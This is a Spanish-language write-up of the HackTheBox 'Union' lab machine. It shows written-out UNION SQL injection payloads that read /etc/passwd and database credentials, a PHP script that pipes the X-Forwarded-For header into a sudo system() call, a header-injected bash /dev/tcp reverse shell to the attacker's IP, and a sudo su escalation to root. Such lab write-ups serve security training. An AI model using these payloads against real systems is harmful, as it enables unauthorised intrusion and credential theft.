+++ 
draft = false
date = 2025-12-26T21:03:38Z
title = "Union Machine - HackTheBox"
kind = "machine"
os = "Linux"
difficulty = "Medium"
description = "Writeup de Union (HTB, Medium): SQL injection UNION para leer archivos y credenciales, inyección de comandos vía X-Forwarded-For en firewall.php y escalada con sudo sin contraseña."
slug = ""
authors = []
tags = ["SQLI"]
categories = []
externalLink = ""
series = []
+++

# Enumeración Nmap

Realizamos un escaneo de los puertos, encontrando como resultado el puerto `80` abierto, que está corriendo el servicio `HTTP`

```bash
nmap -p- --open -sS -vvv --min-rate 5000 -n -Pn 10.10.11.233 -oG allPorts
```

<img alt="Captura de Union Machine: Enumeración Nmap" width="551" height="166" decoding="async" src="/images/Pasted image 20251226152119.png" style="width:100%; height:auto; display:block; margin:auto;">

# Enumeración puerto 80

Viendo la página en el puerto 80, tenemos que podemos verificar `players` para ver si son elegibles para participar en algún torneo

<img alt="Captura de Union Machine: Enumeración puerto 80" width="732" height="347" loading="lazy" decoding="async" src="/images/Pasted image 20251226152243.png" style="width:100%; height:auto; display:block; margin:auto;">

Si ponemos algún valor, aparece un mensaje, y un apartado para ir a `http:10.10.11.128/challenge.php`

<img alt="Captura de Union Machine: Enumeración puerto 80" width="540" height="271" loading="lazy" decoding="async" src="/images/Pasted image 20251226152400.png" style="width:100%; height:auto; display:block; margin:auto;">

Yendo a `challenge.php` encontramos algo similar a la página anterior, solo que se nos pide una `flag`

<img alt="Captura de Union Machine: Enumeración puerto 80" width="744" height="303" loading="lazy" decoding="async" src="/images/Pasted image 20251226152507.png" style="width:100%; height:auto; display:block; margin:auto;">

# SQLinjection

Interceptando la petición de la página principal en `burpsuite`, probamos inyecciones sql básicas, teniendo éxito en la `Union injection` con el siguiente payload

```bash
celero0' UNION SELECT 1;--+-
```

<img alt="Captura de Union Machine: SQLinjection" width="1045" height="294" loading="lazy" decoding="async" src="/images/Pasted image 20251226153043.png" style="width:100%; height:auto; display:block; margin:auto;">

## Viendo las bases de datos

Podemos ver que solo tiene una columna la consulta, por lo tanto procederemos a investigar por las bases de datos

```bash
celero0' UNION SELECT GROUP_CONCAT(schema_name) FROM information_schema.schemata;-- -
```

Teniendo como resultado las siguientes bases de datos `mysql,information_schema,performance_schema,sys,november`, la que parece más interesante es la última, `november`.

## Viendo las tablas

Para ver las tablas de la base de datos `november`, tenemos el siguiente payload

```bash
celero0' UNION SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema='november';-- -
```

El cual como resultado nos arroja que existe las tablas `flag` y `players`

<img alt="Captura de Union Machine: Viendo las tablas" width="1131" height="138" loading="lazy" decoding="async" src="/images/Pasted image 20251226154541.png" style="width:100%; height:auto; display:block; margin:auto;">

## Viendo las columnas

Para ver el nombre de la columna de la tabla `flag` tenemos el siguiente payload

```bash
celero0' UNION SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='flag';-- -
```

Mostrando que existe solo una columna llamada `one`

<img alt="Captura de Union Machine: Viendo las columnas" width="1075" height="126" loading="lazy" decoding="async" src="/images/Pasted image 20251226155306.png" style="width:100%; height:auto; display:block; margin:auto;">

## Viendo los valores de la columna

Para ver los valores de la columna `one` tenemos el siguiente payload

```bash
celero0' UNION SELECT GROUP_CONCAT(one) FROM november.flag;--+-
```

Que nos muestra como valor una flag `UHC{F1rst_5tep_2_Qualify}`

<img alt="Captura de Union Machine: Viendo los valores de la columna" width="1218" height="123" loading="lazy" decoding="async" src="/images/Pasted image 20251226155629.png" style="width:100%; height:auto; display:block; margin:auto;">

Insertamos la flag en `/challenge.php` y tenemos el siguiente mensaje

Primero nos redirige hacia `/firewall.php`, y nos aparece el mensaje que ahora podemos acceder a `SSH`

<img alt="Captura de Union Machine: Viendo los valores de la columna" width="1062" height="506" loading="lazy" decoding="async" src="/images/Pasted image 20251226172148.png" style="width:100%; height:auto; display:block; margin:auto;">

Escaneando por el puerto 22, vemos que ahora el puerto `SSH` está abierto pero no tenemos credenciales válidas

<img alt="Captura de Union Machine: Viendo los valores de la columna" width="666" height="128" loading="lazy" decoding="async" src="/images/Pasted image 20251226172241.png" style="width:100%; height:auto; display:block; margin:auto;">


## Read files con SQLI

Como no tenemos credenciales válidas para conectarnos por `SSH` procedemos a intentar leer archivos mediante SQLI

Para cargar archivos locales desde SQL tenemos la siguiente forma

```bash
SELECT LOAD_FILE('/etc/passwd');
```

adaptándolo a nuestro payload quedaría así

```bash
celero0' UNION SELECT LOAD_FILE('/etc/passwd');--+-
```

Tenemos como resultado el siguiente, el cual demuestra que tenemos capacidad de listado de archivos

<img alt="Captura de Union Machine: Read files con SQLI" width="1202" height="293" loading="lazy" decoding="async" src="/images/Pasted image 20251226172645.png" style="width:100%; height:auto; display:block; margin:auto;">

Por tanto procedemos a intentar leer el archivo `config.php`, que por defecto se podría encontrar en `/var/www/html/config.php`

Encontramos las credenciales de la base de datos: `uhc:uhc-11qual-global-pw`

<img alt="Captura de Union Machine: Read files con SQLI" width="1108" height="185" loading="lazy" decoding="async" src="/images/Pasted image 20251226172904.png" style="width:100%; height:auto; display:block; margin:auto;">

# Acceso a la máquina

Probamos si es que se reutilizan las credenciales de la base de datos en `SSH`, y obtenemos acceso a la máquina, y encontramos la flag de usuario

<img alt="Captura de Union Machine: Acceso a la máquina" width="700" height="443" loading="lazy" decoding="async" src="/images/Pasted image 20251226173316.png" style="width:100%; height:auto; display:block; margin:auto;">

# Escalada de privilegios

Viendo los archivos `.php` en el directorio `/var/www/html` tenemos el archivo
`firewall.php`, el cual es el siguiente

<img alt="Captura de Union Machine: Escalada de privilegios" width="923" height="547" loading="lazy" decoding="async" src="/images/Pasted image 20251226173510.png" style="width:100%; height:auto; display:block; margin:auto;">

La parte importante se concentra acá, el script verifica si existe la cabecera `HTTP_X_FORWARDED_FOR`, si existe ejecuta `iptables` con privilegios sudo
tomando como valor la `IP` que aparece en `HTTP_X_FORWARDED_FOR`.

```php
<?php
  if (isset($_SERVER['HTTP_X_FORWARDED_FOR'])) {
    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
  } else {
    $ip = $_SERVER['REMOTE_ADDR'];
  };
  system("sudo /usr/sbin/iptables -A INPUT -s " . $ip . " -j ACCEPT");
?>

```

## Explotando script mal configurado

Por lo tanto nos podemos aprovechar de la mala configuración para ejecutar un comando arbitrario, para probar si es vulnerable haremos lo siguiente

```bash
X-FORWARDED-FOR: 10.10.10.10;ping 10.10.14.20;
```

<img alt="Captura de Union Machine: Explotando script mal configurado" width="613" height="255" loading="lazy" decoding="async" src="/images/Pasted image 20251226175349.png" style="width:100%; height:auto; display:block; margin:auto;">

y verificamos las trazas `ICMP` con `tcpdump` de la siguiente forma

```bash
tcpdump -i tun0 icmp
```

y tenemos respuestas, por lo tanto se ejecuta el RCE

<img alt="Captura de Union Machine: Explotando script mal configurado" width="755" height="154" loading="lazy" decoding="async" src="/images/Pasted image 20251226175317.png" style="width:100%; height:auto; display:block; margin:auto;">

Por tanto ahora procedemos a enviarnos una consola inversa, el payload será el siguiente

```bash
X-FORWARDED-FOR:;bash -c 'bash -i >& /dev/tcp/10.10.14.20/4443 0>&1';
```

<img alt="Captura de Union Machine: Explotando script mal configurado" width="620" height="235" loading="lazy" decoding="async" src="/images/Pasted image 20251226175547.png" style="width:100%; height:auto; display:block; margin:auto;">

y nos ponemos en escucha con `nc` de la siguiente forma

```bash
nc -nlvp 4443
```

y obtenemos la shell, con el usuario `www-data`

<img alt="Captura de Union Machine: Explotando script mal configurado" width="658" height="131" loading="lazy" decoding="async" src="/images/Pasted image 20251226175616.png" style="width:100%; height:auto; display:block; margin:auto;">

Procedemos a ver los permisos `sudo` que tiene, y vemos que podemos ejecutar `sudo`, sin proporcionar contraseña y con cualquier argumento

<img alt="Captura de Union Machine: Explotando script mal configurado" width="763" height="155" loading="lazy" decoding="async" src="/images/Pasted image 20251226175653.png" style="width:100%; height:auto; display:block; margin:auto;">

Por tanto nos convertiremos en el usuario `root` con el comando `sudo su` y procederemos a leer la flag de `/root/root.txt`

<img alt="Captura de Union Machine: Explotando script mal configurado" width="399" height="130" loading="lazy" decoding="async" src="/images/Pasted image 20251226175751.png" style="width:100%; height:auto; display:block; margin:auto;">

Comprometiendo totalmente el sistema.
